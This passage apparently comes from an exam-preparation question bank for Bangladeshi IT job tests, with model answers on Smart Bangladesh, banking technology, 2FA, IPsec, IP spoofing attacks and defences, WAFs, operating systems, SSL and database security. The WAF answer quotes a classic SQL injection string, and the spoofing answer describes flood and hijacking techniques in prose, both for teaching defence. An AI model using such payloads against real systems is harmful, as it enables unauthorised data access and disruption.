    **Conclusion.** The fifty-year record is one of a country that outperformed every expectation on human development and poverty reduction while building a real industrial base. The next fifty will be judged on whether that growth can be made **inclusive, climate-resilient and diversified**.

    *(Written with reference to the position as of 2026.)*

5. **“Smart Bangladesh” সংক্ষেপে আলোচনা করুন।** *[National Skills Development Authority – NSDA Post: Programmer; Date: 10 March, 2024 Exam Taker: NSDA; Total:90 GK:60, T:30 [bitbox it book 377]]*


Answer: (এটি সাধারণ জ্ঞানের প্রশ্ন, নেটওয়ার্ক-নিরাপত্তার ফাইলে ভুল করে এসেছে।)

    **স্মার্ট বাংলাদেশ**

    **স্মার্ট বাংলাদেশ** হলো ২০৪১ সালের মধ্যে বাংলাদেশকে একটি **জ্ঞানভিত্তিক, উদ্ভাবনী ও প্রযুক্তিনির্ভর উন্নত রাষ্ট্রে** রূপান্তরের ভিশন। ২০২২ সালের ডিসেম্বরে এটি আনুষ্ঠানিকভাবে ঘোষণা করা হয় এবং এটি **"ডিজিটাল বাংলাদেশ (২০০৯–২০২১)"**-এর পরবর্তী ধাপ হিসেবে উপস্থাপিত হয়। ডিজিটাল বাংলাদেশের লক্ষ্য ছিল সেবা **অনলাইনে আনা**; স্মার্ট বাংলাদেশের লক্ষ্য সেই সেবাকে **স্বয়ংক্রিয়, কাগজবিহীন ও নাগরিককেন্দ্রিক** করা।

    চারটি মূল স্তম্ভ

| # | স্তম্ভ | লক্ষ্য |
|---|---|---|
| ১ | **স্মার্ট সিটিজেন** | প্রত্যেক নাগরিকের ডিজিটাল সাক্ষরতা ও দক্ষতা; সবার জন্য **স্মার্ট জাতীয় পরিচয়পত্র (Digital ID)**; প্রযুক্তি ব্যবহারে সক্ষম ও উদ্ভাবনী মানসিকতা |
| ২ | **স্মার্ট গভর্নমেন্ট** | শতভাগ **পেপারলেস ও ক্যাশলেস** সরকারি সেবা; স্বয়ংক্রিয়, স্বচ্ছ ও আন্তঃসংযুক্ত (interoperable) প্ল্যাটফর্ম; নাগরিককে অফিসে যেতে না হওয়া |
| ৩ | **স্মার্ট ইকোনমি** | ক্যাশলেস লেনদেন, এআই–আইওটি–ব্লকচেইনভিত্তিক শিল্প, স্টার্টআপ ও ফ্রিল্যান্সিং ইকোসিস্টেম, স্মার্ট সিটি ও স্মার্ট গ্রিড, আইসিটি রপ্তানি |
| ৪ | **স্মার্ট সোসাইটি** | অন্তর্ভুক্তিমূলক ও বৈষম্যহীন সমাজ — "কেউ পিছিয়ে থাকবে না"; সাইবার নিরাপত্তা, ডিজিটাল স্বাস্থ্যসেবা ও ডিজিটাল অধিকার নিশ্চিতকরণ |

    মূল লক্ষ্যসমূহ
    - ২০৪১ সালের মধ্যে **উচ্চ আয়ের দেশে** উন্নীত হওয়া এবং চরম দারিদ্র্য দূর করা।
    - সব সরকারি সেবা **ডিজিটাল ও স্বয়ংক্রিয়** করা।
    - **ক্যাশলেস সোসাইটি** গড়ে তোলা।
    - দেশজুড়ে উচ্চগতির ইন্টারনেট ও ডিজিটাল অবকাঠামো পৌঁছে দেওয়া।
    - আইসিটি খাতকে রপ্তানি ও কর্মসংস্থানের বড় উৎসে পরিণত করা।

    চ্যালেঞ্জ
    - **ডিজিটাল বৈষম্য** — শহর ও গ্রামের, এবং ধনী ও দরিদ্রের মধ্যে প্রযুক্তি-প্রবেশাধিকারের পার্থক্য।
    - **সাইবার নিরাপত্তা ও তথ্য সুরক্ষা** — সেবা যত ডিজিটাল হবে, ঝুঁকিও তত বাড়বে।
    - **দক্ষ জনবলের ঘাটতি** এবং সরকারি কর্মীদের প্রশিক্ষণ।
    - নির্ভরযোগ্য **বিদ্যুৎ ও ব্রডব্যান্ড** অবকাঠামো, বিশেষত প্রত্যন্ত অঞ্চলে।
    - বাস্তবায়নযোগ্য **মাস্টারপ্ল্যান** ও ধারাবাহিক অর্থায়ন।

    মনে রাখার মতো
    - সংক্ষিপ্ত উত্তর: **স্মার্ট বাংলাদেশ = ২০৪১ সালের মধ্যে স্মার্ট সিটিজেন, স্মার্ট গভর্নমেন্ট, স্মার্ট ইকোনমি ও স্মার্ট সোসাইটি — এই চার স্তম্ভের ওপর ভিত্তি করে একটি প্রযুক্তিনির্ভর উন্নত রাষ্ট্র।**
    - উল্লেখযোগ্য যে এটি তৎকালীন সরকারের ঘোষিত ভিশন; **২০২৪ সালের রাজনৈতিক পটপরিবর্তনের পর** এর বাস্তবায়ন ও নামকরণ নিয়ে পরিবর্তন এসেছে। পরীক্ষায় প্রশ্নটি এলে উপরের **চার স্তম্ভ ও লক্ষ্যই** প্রত্যাশিত উত্তর। *(তথ্য হালনাগাদ: ২০২৬।)*

6. **Focus Writing in English “Technology and Banking Sector of Bangladesh”** *[compact it 523]*


Answer: (This is an English focus-writing question that appears inside the network-security paper.)

    **Technology and the Banking Sector of Bangladesh**

    Technology has changed banking in Bangladesh more in the last fifteen years than in the fifty before them. A sector once defined by branch counters, ledgers and cheque books now runs on real-time electronic settlement and a mobile phone in the customer's hand.

    **The infrastructure that made it possible.** Banks first moved from branch-level accounting to **Core Banking Solutions (CBS)**, so that an account belongs to the bank rather than to a branch — the foundation of everything that followed. Bangladesh Bank then built the national rails: **BACH** for electronic cheque clearing, **BEFTN** for batch electronic fund transfers, **RTGS** for high-value real-time settlement, and the **National Payment Switch Bangladesh (NPSB)** for interbank ATM, POS and internet-banking transactions. RTGS now handles over a million transactions a month, and NPSB has been extended so that bank accounts and mobile wallets can transfer directly to each other.

    **Reaching the unbanked.** The greatest change has been in **financial inclusion**. **Mobile Financial Services** — bKash, Nagad, Rocket and others — brought payments, remittances and savings to tens of millions of people who had never held a bank account, and they did it through ordinary mobile phones rather than branches. **Agent banking** extended formal banking into rural areas: by mid-2026 about 30 banks operated roughly twenty thousand outlets through some fifteen thousand agents, serving over 27 million accounts, most of them rural, and nearly half of the deposit accounts belong to women. One agent outlet now serves about 8,500 people, against more than 15,000 for a traditional branch.

    **Inside the bank.** Technology has reshaped operations as much as the customer experience: **biometric e-KYC** allows paperless account opening in minutes; **AI and machine learning** score transactions in real time for fraud; **ATMs, CDMs and POS terminals** moved routine cash handling out of the branch; **internet and mobile banking apps** provide 24-hour transfers, utility payment and card control; and **data analytics** supports credit scoring and regulatory reporting.

    **The challenges that come with it.** Greater digitisation means a wider attack surface. **Cybersecurity** is now a first-order risk for the sector — the 2016 Bangladesh Bank reserve heist remains the clearest warning — and compliance with the Bangladesh Bank ICT Security Guideline, PCI-DSS and sound **data-privacy** practice is essential. Other concerns are the **digital divide** between urban and rural customers, **interoperability** between competing wallets, the risk of **MFS-related fraud** aimed at less literate users, legacy systems that are hard to integrate, and a shortage of skilled IT staff inside banks.

    **Conclusion.** Technology has turned Bangladeshi banking from a branch-based service into a round-the-clock digital ecosystem, and in doing so has brought millions of people into the formal financial system for the first time. Sustaining that gain now depends less on new features than on **security, trust and inclusion** — protecting the systems, protecting the customer's data, and making sure the people reached last are not left behind again.

    *(Figures as of 2026.)*

### Cryptography & Network Security Core (5)

1. **(a) What is 2-factor authentication? Describe it with an example.** *[Bangladesh Public Service Commission Ministry of Power, Energy and Mineral Resources Assistant Maintenance Engineer; Date: 30 May, 2025 Exam Taker: BPSC; Written [bitbox it book 65]]*

   Answer: Two-Factor Authentication (2FA) is a security process that requires a user to provide two independent proofs of identity from two different categories before access is granted. Even if an attacker steals the password, the account remains safe because the second factor is missing.

   The three factor categories:
   - Something you know — password, PIN, security answer.
   - Something you have — smartphone, hardware key (YubiKey), smart card.
   - Something you are — fingerprint, face ID, iris scan.

   True 2FA picks one factor from two different categories. Picking two from the same category (e.g., password + security question) is NOT 2FA.

   Example — Online bank login:
   - Step 1 (something you know): user enters username + password.
   - Step 2 (something you have): bank sends a 6-digit OTP to the registered mobile; user enters it within 30 seconds.
   - Access granted only after both steps pass.

   Common 2FA methods:
   - SMS OTP — quick but vulnerable to SIM-swapping.
   - Authenticator app (Google Authenticator, TOTP) — generates a time-based code every 30 s; more secure.
   - Push notification — approve/deny tap on a trusted device.
   - Hardware key (YubiKey) — plug into USB; phishing-resistant.
   - Biometric — fingerprint or Face ID on the device.

2. **What is IPSec? Describe components of IPSec. (05)** *[বাংলাদেশ পল্লী বিদ্যুতায়ন বোর্ড (BREB) তারিখ: ২১/১২/২০২৫ পূর্ণমান: ১০০ সময়: ২.০০ ঘণ্টা পদের নাম: সহকারী প্রোগ্রামার [bitbox it book 313]]*


Answer: **IPsec (Internet Protocol Security)** is a framework of open standards from the IETF that secures communication **at the network layer (Layer 3)**, by adding authentication, integrity, anti-replay protection and encryption to IP packets.

    Why "at the network layer" matters
    - Because it works below the transport layer, **every application is protected automatically** — no change is needed in the application itself. TLS, by contrast, must be built into each application.
    - This is what makes IPsec the normal choice for **site-to-site VPNs** between offices.

    The components

| # | Component | What it provides | What it does NOT provide |
|---|---|---|---|
| 1 | **AH — Authentication Header** | data-origin **authentication**, connectionless **integrity**, **anti-replay**. It hashes the payload *and* the immutable parts of the IP header | **no encryption** — the data is still readable |
| 2 | **ESP — Encapsulating Security Payload** | **encryption** (confidentiality) with a symmetric cipher such as AES, plus integrity, authentication and anti-replay | it does not protect the outer IP header |
| 3 | **IKE — Internet Key Exchange** | automatic key management: authenticates the peers, negotiates the algorithms, and derives the shared session keys | — |
| 4 | **SA — Security Association** | the agreement itself: which algorithms, which keys, which lifetime. It is **one-directional**, so each direction needs its own SA. Identified by the **SPI** (Security Parameter Index) | — |
| 5 | **SPD — Security Policy Database** | the rule table that decides, per packet, whether to protect it, bypass it, or drop it | — |

    How IKE works, in two phases
    ```
    PHASE 1  (Main Mode - 6 messages, or Aggressive Mode - 3 messages)
      - authenticate the two peers (pre-shared key or certificate)
      - build a secure, encrypted IKE channel between them
      - Main Mode protects the identities; Aggressive Mode is faster but exposes them

    PHASE 2  (Quick Mode)
      - inside that secure channel, negotiate the actual IPsec SAs:
        which cipher, which keys, how long they live
    ```

    The two modes of operation

| | **Transport mode** | **Tunnel mode** |
|---|---|---|
| What is protected | only the **payload**; the original IP header stays visible | the **entire original packet**, header included |
| New header added | no | yes — a new outer IP header |
| Addresses hidden | no | **yes** |
| Overhead | lower | higher |
| Typical use | **host-to-host**, end-to-end on a trusted network | **site-to-site VPN** between two gateways |

    ```
    Original :              [ IP header | TCP | Data ]
    Transport: [ IP header | ESP header | TCP | Data | ESP trailer ]
    Tunnel   : [ NEW IP hdr | ESP header | IP header | TCP | Data | ESP trailer ]
                                          \________ all encrypted ________/
    ```

    Where IPsec is used
    - Site-to-site and remote-access **VPNs**; securing routing protocol updates sent over the public internet; and host-to-host protection inside a data centre.

    Points to note
    - In practice almost everyone uses **ESP**, not AH, because confidentiality is wanted and ESP also provides integrity. AH also breaks through **NAT**, since NAT changes the IP header that AH is protecting.
    - IPsec is **mandatory** in IPv6 and optional (but universally available) in IPv4.

   The parts of IPsec
   ![The IPsec architecture: Authentication Header, Encapsulating Security Payload, Security Associations, and the Internet Key Exchange protocol](images/ipsec-architecture-gfg.webp)

   ***IPsec** is a suite that secures traffic at the IP layer. Components: **AH (Authentication Header)** — authentication and integrity, no encryption; **ESP (Encapsulating Security Payload)** — encryption plus optional authentication; **SA (Security Association)** — the agreed set of algorithms and keys for one direction; **IKE (Internet Key Exchange)** — negotiates the SAs and exchanges keys. Two modes: **transport** (payload only, host to host) and **tunnel** (the whole packet wrapped in a new one, gateway to gateway — what site-to-site VPNs use). (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

   ![IPsec tunnel mode, where the original IP packet is encrypted in full and wrapped inside a new IP packet between the two gateways](images/ipsec-tunnel-gfg.webp)

   *In tunnel mode even the original IP header is hidden, so the internal addressing of both sites stays private. (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

3. **What is a spoofed packet, and how can it be used in network attacks?** *[Bangladesh Planning Commission Assistant Programmer; Date: 03 February 2024 Exam taker: BPSC; Sort Question and Broad Question:20+60 [bitbox it book 325]]*


Answer: A **spoofed packet** is an IP packet in which the sender has **deliberately written a false source IP address** into the header, to hide their real identity or to impersonate a trusted machine.

    Why it is possible at all
    - IP has **no authentication of the source address**. A router forwards a packet based only on its *destination*; nothing checks that the source address is genuine. Writing any value there takes one line of code.
    - The attacker usually cannot see the replies, because those go to the forged address instead — which is why spoofing suits **one-way** attacks best.

    How spoofed packets are used in attacks

| Attack | How the spoofing is used |
|---|---|
| **DDoS reflection and amplification** | The attacker sends small queries to open DNS, NTP or memcached servers with the **victim's IP as the source**. Every server replies to the victim, with a response many times larger than the query. The victim is flooded by innocent third parties, and the attacker's own address never appears |
| **TCP SYN flood** | SYN packets are sent from unreachable spoofed addresses. The server allocates memory for each half-open connection and waits for an ACK that never comes, until the connection table is exhausted |
| **Bypassing IP-based trust** | Firewall rules that allow "anything from 192.168.1.0/24" can be defeated by forging an address inside that range. This is why an IP address must never be used as an authentication credential |
| **Man-in-the-Middle** | Combined with **ARP spoofing** on a LAN, forged packets let the attacker sit between two trusted endpoints and read or alter the traffic |
| **Session hijacking (blind spoofing)** | The attacker forges the address of a machine in an established TCP session and guesses the sequence numbers to inject data |
| **Hiding the origin** | Any scan or attack sent from a forged address makes tracing and attribution very difficult |
| **Smurf attack** | A ping is sent to a network's broadcast address with the victim's IP as the source, so every host on that network replies to the victim |

    Defences

| Defence | What it does |
|---|---|
| **Ingress / egress filtering (BCP 38)** | an ISP or edge router drops any outgoing packet whose source address does not belong to its own network — the single most effective measure |
| **Reverse Path Forwarding (uRPF)** | the router drops a packet if the route back to its claimed source does not point out of the interface it arrived on |
| **Do not authenticate by IP** | use cryptographic authentication — IPsec, TLS certificates, tokens |
| **SYN cookies** | the server stores no state for a half-open connection, so a SYN flood cannot exhaust its memory |
| **Random initial sequence numbers** | makes blind session hijacking impractical |
| **Rate limiting and anti-DDoS services** | absorb and filter reflected floods |
| **Dynamic ARP Inspection, DHCP snooping** | stop the LAN-level spoofing that enables MITM |

    Points to note
    - Spoofing is a **network-layer** problem that encryption alone does not solve: a spoofed packet can still flood a link even if its contents are meaningless.
    - The root cause is that IPv4 was designed for a trusted research network. **Ingress filtering at the source network** is the fix, which is why it needs every ISP to cooperate.

4. **(a) What is authentication? With example write a short note on “Two factor authentication”. [5 marks]** *[Bangladesh Public Service Commission Assistant Maintenance Engineer; Date: 09 February, 2024 Exam Taker: BPSC; Written [bitbox it book 335]]*


    Answer:

    What authentication is
    - **Authentication** is the process of **verifying that someone or something really is who they claim to be**, before access to any resource is granted.
    - It must not be confused with the two terms around it:

| Term | The question it answers |
|---|---|
| **Identification** | *Who do you claim to be?* (a username) |
| **Authentication** | *Can you prove it?* (a password, an OTP, a fingerprint) |
| **Authorisation** | *What are you allowed to do?* (read-only, admin) |
| **Accounting / audit** | *What did you actually do?* (the log) |

    - Authentication is based on **factors**, grouped into three categories:
      1. **Knowledge — something you know**: a password, a PIN, a security question.
      2. **Possession — something you have**: a phone receiving an OTP, an authenticator app, a hardware token, a smart card.
      3. **Inherence — something you are**: a fingerprint, a face, an iris, a voice.
      - (Two more are sometimes added: **somewhere you are** — location — and **something you do** — typing rhythm.)

    Two-Factor Authentication (2FA)
    - **2FA requires two factors from two *different* categories** before access is granted.
    - The emphasis on *different* is the whole point. A password plus a security question is **not** 2FA, because both are things you know, and both can be stolen in the same phishing attack.
    - Why it works: a stolen password alone becomes useless. The attacker would also need physical possession of the registered phone, which a remote attacker does not have.

    Example — logging in to internet banking
    ```
    1. The user enters the username and password.                 <- KNOWLEDGE
    2. The server verifies them. If wrong, access is denied here.
    3. The server generates a 6-digit time-based OTP and sends it
       to the user's registered mobile number / authenticator app. <- POSSESSION
    4. The user enters the OTP, which is valid for about 30-60 seconds.
    5. Only if both factors are correct is access granted.
    ```
    - Result: even if the password is phished or leaked in a database breach, the attacker cannot log in without the user's phone.

    The methods, from weakest to strongest

| Method | Strength | Weakness |
|---|---|---|
| SMS OTP | basic | **SIM swap** fraud, SMS interception |
| Email OTP | basic | only as secure as the email account |
| **TOTP app** (Google / Microsoft Authenticator) | good | the phone can still be malware-infected |
| Push approval | good | "approval fatigue" — users tap yes without reading |
| **Hardware key (FIDO2 / YubiKey)** | **strongest** | cost; it can be lost |
| Biometric | good as a second factor | cannot be changed once compromised |

    Points to note
    - 2FA defeats password reuse, phishing of the password alone, and credential-stuffing attacks — the three most common causes of account takeover.
    - **MFA** (multi-factor) means two **or more** factors; 2FA is the special case of exactly two.
    - Always provide **backup codes**, or a user who loses their phone is permanently locked out.

5. **Write the difference between WPA firewall and Network Firewall.** *[BR-Powergen Post: Assistant Engineer Date: 29 March, 2024 Exam Taker: BUET Marks: GK:60; Written: 5*8=40 [bitbox it book 385]]*


    Answer: (Note on the question: **"WPA firewall" is read here as Web Application Firewall (WAF)**, since WPA itself — Wi-Fi Protected Access — is a wireless encryption standard, not a firewall. The comparison asked for is therefore **WAF versus a traditional network firewall**.)

    What each one is
    - A **network firewall** stands at the boundary of a network and decides, packet by packet, which traffic may cross. It works with **IP addresses, ports and protocols**.
    - A **Web Application Firewall (WAF)** stands directly in front of a web application and inspects the **content of the HTTP/HTTPS requests** — the URL, the parameters, the headers, the cookies, the body — looking for attacks aimed at the application itself.

| Feature | **Web Application Firewall (WAF)** | **Network Firewall** |
|---|---|---|
| **OSI layer** | Layer 7 — Application | Layers 3 and 4 — Network and Transport |
| **What it inspects** | HTTP/HTTPS payloads: URLs, parameters, headers, cookies, form data | IP headers, port numbers, TCP/UDP flags, connection state |
| **Understands** | the application's logic and the meaning of a request | only addresses, ports and connection state |
| **Blocks** | SQL injection, XSS, CSRF, path traversal, file-inclusion, bot and scraping traffic — the **OWASP Top 10** | unauthorised IP addresses, closed-port access, port scanning, some network floods |
| **Encrypted traffic** | must **terminate TLS** to see inside the request | cannot see inside TLS at all |
| **Where it sits** | directly in front of the web servers, or as a cloud service | at the network perimeter, on the router or the gateway |
| **Rule style** | signatures plus positive/negative security models, often learning | allow/deny rules on address, port and protocol |
| **Typical example** | ModSecurity, AWS WAF, Cloudflare WAF, F5 ASM | Cisco ASA, pfSense, iptables, FortiGate |
| **What it misses** | non-HTTP attacks entirely | every application-layer attack, because the packets look perfectly valid |

    Why both are needed — the key point
    - A SQL-injection request is, at the network level, a **completely normal HTTPS packet to port 443**. The network firewall must allow it, because the website has to work. Only a WAF can look inside and see `' OR 1=1--` in the parameter.
    - Conversely a WAF knows nothing about an SSH brute-force attempt on port 22, a port scan, or a flood of UDP traffic. Only the network firewall sees those.
    - So they are **complementary layers**, not alternatives — the classic "defence in depth" arrangement:
    ```
    Internet --> Network firewall (ports, addresses) --> WAF (request content) --> Web server
    ```

    Points to note
    - A third type, the **Next-Generation Firewall (NGFW)**, blends the two: it is a network firewall that also does deep packet inspection, application awareness and intrusion prevention. It does not fully replace a dedicated WAF for a serious web application.
    - If the question really did mean **WPA**: WPA/WPA2/WPA3 are **Wi-Fi encryption and authentication** standards for the wireless link — they encrypt the radio traffic between a device and the access point, and they filter nothing. Saying this explicitly is safer than guessing silently.

### Operating System Questions (Misplaced) (2)

1. **What is Operating System? Describe functions of Operating System and its services. (05)** *[বাংলাদেশ পল্লী বিদ্যুতায়ন বোর্ড (BREB) তারিখ: ২১/১২/২০২৫ পূর্ণমান: ১০০ সময়: ২.০০ ঘণ্টা পদের নাম: সহকারী প্রোগ্রামার [bitbox it book 315]]*


    Answer: (This is an operating-systems question that appears inside the network-security paper.)

    What an operating system is
    - An **operating system (OS)** is the **system software** that sits between the computer's **hardware** and the **user's applications**. It manages all the hardware resources, gives programs a safe environment to run in, and hides the complexity of the hardware behind a simple interface.
    - Two ways of describing its role:
      - **Resource manager** — it decides which program gets the CPU, the memory, the disk and the devices, and when.
      - **Extended (virtual) machine** — it turns the raw, awkward hardware into a clean set of services, so a programmer writes `fopen("data.txt")` instead of moving a disk head.
    ```
             +---------------------------+
             |     User applications     |   browser, Word, a C program
             +---------------------------+
             |     System programs       |   compiler, shell, utilities
             +---------------------------+
             |     OPERATING SYSTEM      |   kernel: scheduler, memory manager,
             +---------------------------+   file system, device drivers
             |        HARDWARE           |   CPU, RAM, disk, I/O devices
             +---------------------------+
    ```

    Core functions of an OS

| # | Function | What it does |
|---|---|---|
| 1 | **Process management** | create, schedule, suspend and terminate processes; allocate CPU time with algorithms such as FCFS, SJF, Round Robin and Priority; handle synchronisation and prevent or detect **deadlock** |
| 2 | **Memory management** | track which memory is free and which is allocated; allocate and release memory for each process; provide **virtual memory** through paging and segmentation; swap pages between RAM and disk |
| 3 | **File system management** | organise data into files and directories; control creation, reading, writing and deletion; manage free space; enforce file permissions |
| 4 | **Device (I/O) management** | talk to every peripheral through its **device driver**; handle interrupts; use **buffering, caching and spooling** to keep slow devices from holding up the CPU |
| 5 | **Security and protection** | authenticate users; keep processes isolated from each other; enforce access control; separate **kernel mode** from **user mode** so a faulty program cannot damage the system |
| 6 | **Secondary storage management** | allocate disk space, schedule disk requests, manage free blocks |
| 7 | **Networking** | provide the protocol stack and the socket interface |
| 8 | **User interface** | the command-line shell and/or the graphical interface |
| 9 | **Job accounting** | record which user or process consumed which resources |
| 10 | **Error detection and handling** | detect hardware faults, I/O errors and software exceptions, and respond safely |

    Services an OS provides to programs
    - **Program execution** — load a program into memory, run it, and end it cleanly.
    - **I/O operations** — read and write devices without the program touching the hardware.
    - **File system manipulation** — create, open, read, write, delete, set permissions.
    - **Inter-process communication (IPC)** — pipes, message queues, shared memory, sockets.
    - **Error detection and handling.**
    - **Resource allocation** among multiple users and processes.
    - **Protection and security.**
    - **Accounting** of resource usage.
    - These are reached from a program through **system calls** — `open()`, `read()`, `fork()`, `exec()`, `wait()`.

    Points to note
    - A good one-line definition: *an operating system is the resource manager and the interface between hardware and applications.*
    - **Kernel mode vs user mode** is the hardware feature that makes protection possible: privileged instructions run only in kernel mode, and a user program must make a **system call** to cross the line.

2. **List and briefly describe five principal functions of an operating system.** *[Bangladesh Planning Commission Assistant Programmer; Date: 03 February 2024 Exam taker: BPSC; Sort Question and Broad Question:20+60 [bitbox it book 325]]*


    Answer: (This is an operating-systems question that appears inside the network-security paper.)

    1. Process management
    - Creates, schedules, suspends, resumes and terminates processes, and keeps the state of each one in its **Process Control Block (PCB)**.
    - Allocates CPU time among competing processes using a scheduling algorithm — **FCFS, SJF, Priority, Round Robin**.
    - Handles **synchronisation** between processes that share data (semaphores, mutexes) and prevents, avoids or detects **deadlock**.
    - Performs the **context switch** that moves the CPU from one process to another.

    2. Memory management
    - Keeps track of which parts of main memory are free and which are in use, and by whom.
    - Allocates memory to a process when it starts and reclaims it when it ends.
    - Provides **virtual memory** through **paging** and **segmentation**, so a program can be larger than the physical RAM.
    - Swaps pages between RAM and disk on a page fault, using a replacement policy such as **LRU** or **FIFO**.
    - Enforces **memory protection** so that one process cannot read or write another's memory.

    3. File management
    - Organises data into **files** and **directories** on secondary storage, and hides the physical layout of the disk.
    - Handles create, open, read, write, seek, close and delete.
    - Manages free space, allocation methods (contiguous, linked, indexed) and the directory structure.
    - Enforces **file permissions** — who may read, write or execute each file.

    4. I/O and device management
    - Controls every peripheral through its **device driver**, so the same `read()` call works on a disk, a keyboard or a network card.
    - Handles **interrupts** from devices and dispatches them to the right handler.
    - Uses **buffering** (hold data while the device catches up), **caching** (keep frequently used data in fast memory) and **spooling** (queue print jobs) so that slow devices never stall the CPU.

    5. Security and protection
    - **Authenticates** users (login) and controls what each may access.
    - Keeps processes **isolated** from one another and from the kernel.
    - Separates **kernel mode** from **user mode**, so privileged instructions can only be executed by the OS; a user program must issue a **system call** to cross the boundary.
    - Maintains **access control lists**, audit logs and encryption support.

    Summary

| Function | Manages | Key mechanism |
|---|---|---|
| Process management | the CPU | scheduling, context switch, PCB |
| Memory management | RAM | paging, segmentation, virtual memory |
| File management | files and directories | file system, permissions |
| I/O / device management | peripherals | drivers, interrupts, buffering, spooling |
| Security and protection | users and processes | authentication, isolation, kernel/user mode |

    Points to note
    - All five answer the same question — **who gets which resource, when, and under what rules.** That one sentence ties the list together.
    - Some books list the **user interface** (shell or GUI) and **job accounting** as a sixth and seventh function.

### Software Release Security Practices (1)

1. **As a programmer when you release a software What security should you check before release your software.** *[National Skills Development Authority – NSDA Post: Programmer; Date: 10 March, 2024 Exam Taker: NSDA; Total:90 GK:60, T:30 [bitbox it book 376-377]]*

Answer: Before deploying software to production, a programmer must execute the following security verifications:

    - Input Validation & Output Sanitization: Ensure all incoming user inputs are strictly validated, parameterized against SQL injection, and sanitized against Cross-Site Scripting (XSS).
    - Authentication and Session Security: Verify strong password policies, secure session timeouts, HTTPS-only cookie attributes (Secure, HttpOnly, SameSite), and multi-factor authentication.
    - Authorization and Access Control: Test role-based access control (RBAC) to ensure unauthorized users cannot access privileged API endpoints or tamper with object references (IDOR).
    - Secret and Key Management: Verify that API keys, database credentials, and cryptographic keys are removed from source code and loaded from secure environment variables.
    - Dependency and Vulnerability Scanning: Run Software Composition Analysis (SCA) to identify known CVEs in third-party libraries and execute Static/Dynamic Application Security Testing (SAST/DAST).
    - Cryptographic Implementation: Confirm that sensitive data at rest is encrypted with standard algorithms (AES-256) and passwords are hashed using salted functions like bcrypt or Argon2.
    - Error Handling and Logging: Ensure detailed system error traces and stack traces are suppressed in user responses while audit logs are securely recorded.

## Security Protocols (SSL/TLS, HTTPS) (12)

1. **What is SSL?** *[BCC Assistant Network Engineer 18.10.2025 compact it 1441 (ET: BCC)]*, *[BREB Assistant Hardware & Network Engineer 2019 compact it 1124 (ET: BREB)]*

Answer: SSL (Secure Sockets Layer) is a cryptographic protocol that provides a secure, encrypted channel between a client and a server over an insecure network. It was developed by Netscape in 1995.

   What it provides
   - Encryption — data in transit cannot be read by anyone intercepting it.
   - Authentication — a digital certificate proves the server really is who it claims to be.
   - Integrity — a MAC detects any modification of the data in transit.

   How it works — the handshake
   - The client connects and the server presents its digital certificate.
   - The client verifies the certificate against a trusted Certificate Authority.
   - Both sides agree a random symmetric session key using asymmetric cryptography.
   - All subsequent data is encrypted with that fast symmetric key.

   Important current status
   - All SSL versions are obsolete and insecure. SSL 2.0 and 3.0 are broken (POODLE attack) and must be disabled.
   - The modern replacement is TLS (Transport Layer Security), currently TLS 1.2 and TLS 1.3.
   - The name "SSL" survives in common usage — "SSL certificate" almost always means a TLS certificate.

   Uses
   - HTTPS (port 443), secure email (SMTPS, IMAPS), FTPS, VPN, and any application needing an encrypted channel.

   What SSL does
   ![The SSL/TLS handshake, in which the client and server authenticate and agree a shared session key before encrypted data flows](images/ssl-handshake-gfg.webp)

   *SSL/TLS gives a connection three things: **encryption** (nobody on the path can read it), **authentication** (the certificate proves the server is who it claims), and **integrity** (a MAC detects any tampering). Today the name survives, but the protocol in use is TLS. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

2. **Which client is used to security cannot to a remote server?** *[BARI Assistant Maintenance Engineer 15.11.2025 compact it 1452 (ET: N/A)]*

Answer: The question appears to ask which client is used to connect SECURELY to a remote server. The answer is SSH (Secure Shell).

   - SSH provides an encrypted terminal session to a remote server, on port 22.
   - Common SSH clients: PuTTY (Windows), OpenSSH (`ssh` command on Linux, macOS and modern Windows), MobaXterm, Termius.

   Why SSH and not Telnet
   - Telnet (port 23) sends everything, including the password, in PLAIN TEXT. Anyone sniffing the network reads the credentials directly.
   - SSH encrypts the entire session and also authenticates the server, so it resists both eavesdropping and man-in-the-middle attacks.
   - Telnet should be considered obsolete and disabled on every device.

   Related secure clients

   | Purpose | Insecure protocol | Secure replacement |
   |---|---|---|
   | Remote terminal | Telnet (23) | SSH (22) |
   | File transfer | FTP (21) | SFTP / SCP (22), FTPS (990) |
   | Web | HTTP (80) | HTTPS (443) |
   | Remote desktop | VNC (unencrypted) | RDP with TLS (3389), VNC over SSH tunnel |

3. **Ensure secure communication between a client application and the database server.** *[Sonali Bank PLC Assistant Database Administrator 23.02.2024 compact it 314 (ET: N/A)]*

Answer: Securing the client-to-database channel requires controls at several layers.

   (a) Encryption in transit
   - Enable TLS/SSL on the database listener. MySQL, PostgreSQL, SQL Server and Oracle all support it — `require_secure_transport=ON` in MySQL, `ssl=on` in PostgreSQL, "Force Encryption" in SQL Server.
   - Verify the server certificate on the client, not just encrypt. Without verification the connection is still vulnerable to man-in-the-middle.
   - Use TLS 1.2 or 1.3 only; disable SSLv3 and TLS 1.0/1.1.

   (b) Authentication
   - Strong, unique credentials for the application account; never a shared or default account.
   - Certificate-based or Kerberos authentication where supported, which removes the password from the connection entirely.
   - Never hard-code credentials in source code or config files — use a secrets manager or the OS credential store.
   - Rotate credentials regularly.

   (c) Authorisation
   - Least privilege — grant only the specific SELECT, INSERT, UPDATE needed on the specific tables. No DDL rights, no `sa`/`root`.
   - Separate accounts for read-only reporting and for write operations.
   - Use views and stored procedures to limit what the application can reach.

   (d) Network controls
   - Place the database on a separate VLAN, never in the DMZ and never internet-facing.
   - Firewall rule allowing only the application server's IP to reach the database port.
   - Change the default listener port where practical, and disable remote root login.
   - For remote administration, require a VPN or SSH tunnel.

   (e) Application-side
   - Parameterised queries everywhere, to eliminate SQL injection.
   - Connection pooling with a controlled lifetime.
   - Generic error handling so connection strings and schema details are never exposed.

   (f) Data protection and monitoring
   - Encryption at rest (TDE) and column-level encryption for sensitive fields.
   - Database activity monitoring and audit logging of all connections and privileged operations, forwarded to a SIEM.
   - Regular patching of the database engine and client drivers.

   Securing the client-to-database path
   ![The TLS handshake that authenticates the server and establishes an encrypted session](images/ssl-handshake-gfg.webp)

   *The practical answer is layered: **TLS** on the database connection with server certificate verification (and client certificates where possible); a dedicated, least-privilege database account; the database on a private subnet reachable only from the application tier; strong authentication with rotated credentials held in a secret store rather than in the code; and encryption at rest plus audit logging behind that. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

